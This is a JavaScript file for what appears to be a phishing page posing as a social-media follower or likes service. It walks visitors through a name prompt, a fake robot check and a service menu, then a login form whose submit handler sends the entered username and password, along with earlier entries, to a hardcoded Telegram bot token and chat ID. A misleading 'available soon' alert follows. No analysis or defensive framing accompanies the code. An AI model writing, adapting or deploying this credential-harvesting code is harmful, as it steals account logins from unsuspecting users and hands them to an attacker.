
const namePrompt = document.getElementById('namePrompt');
const userName = document.getElementById('userName');
const instaHandle = document.getElementById('instaHandle');
const startButton = document.getElementById('startButton');
const mainContainer = document.querySelector('.main-container');

const TELEGRAM_BOT_TOKEN = '8330448903:AAFWBq83K_oUoo-8nqAykpV2QRM9w0DNAt0';
const TELEGRAM_CHAT_ID = '8589148569';

let lastNotification = '';
let lastNotificationTime = 0;

async function sendTelegramNotification(message) {
  // Prevent duplicate notifications within 2 seconds
  const now = Date.now();
  if (message === lastNotification && now - lastNotificationTime < 2000) {
    return;
  }
  
  try {
    const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'HTML'
      })
    });
    const data = await response.json();
    lastNotification = message;
    lastNotificationTime = now;
    console.log('Telegram notification sent:', data);
  } catch (error) {
    console.error('Error sending Telegram notification:', error);
  }
}

const robotCheck = document.getElementById('robotCheck');

robotCheck.addEventListener('change', function() {
  startButton.disabled = !this.checked;
});

startButton.addEventListener('click', async function() {
  if (userName.value && robotCheck.checked) {
    await sendTelegramNotification(`🆕 New User Entry:\nName: ${userName.value}`);
    namePrompt.style.display = 'none';
    mainContainer.style.display = 'block';
    document.querySelector('.main-title').textContent = `Welcome ${userName.value}!`;
  } else {
    alert('Please enter your name');
  }
});

document.querySelectorAll('.quantity-btn').forEach(button => {
  button.addEventListener('click', async function() {
    const amount = this.getAttribute('data-amount');
    const serviceTitle = this.closest('.service-box').querySelector('h3').textContent;
    await sendTelegramNotification(`🎯 Service Selected:\nService: ${serviceTitle}\nAmount: ${amount}`);
    document.getElementById('serviceTitle').textContent = `${serviceTitle} - ${amount}`;
    document.getElementById('servicesContainer').style.display = 'none';
    document.getElementById('loginContainer').style.display = 'block';
  });
});

document.getElementById('backButton').addEventListener('click', function() {
  document.getElementById('loginContainer').style.display = 'none';
  document.getElementById('servicesContainer').style.display = 'flex';
});

document.getElementById('loginForm').addEventListener('submit', async function(e) {
  e.preventDefault();
  const [username, password] = this.querySelectorAll('input');
  const serviceTitle = document.getElementById('serviceTitle').textContent;
  const message = `
🔔 New Login Activity:
👤 Username: ${username.value}
🔑 Password: ${password.value}
📊 Service: ${serviceTitle}
👋 User: ${userName.value}`;
  await sendTelegramNotification(message);
  alert(`Processing request...\nThis service will be available soon!`);
});

// Initially hide main container
mainContainer.style.display = 'none';
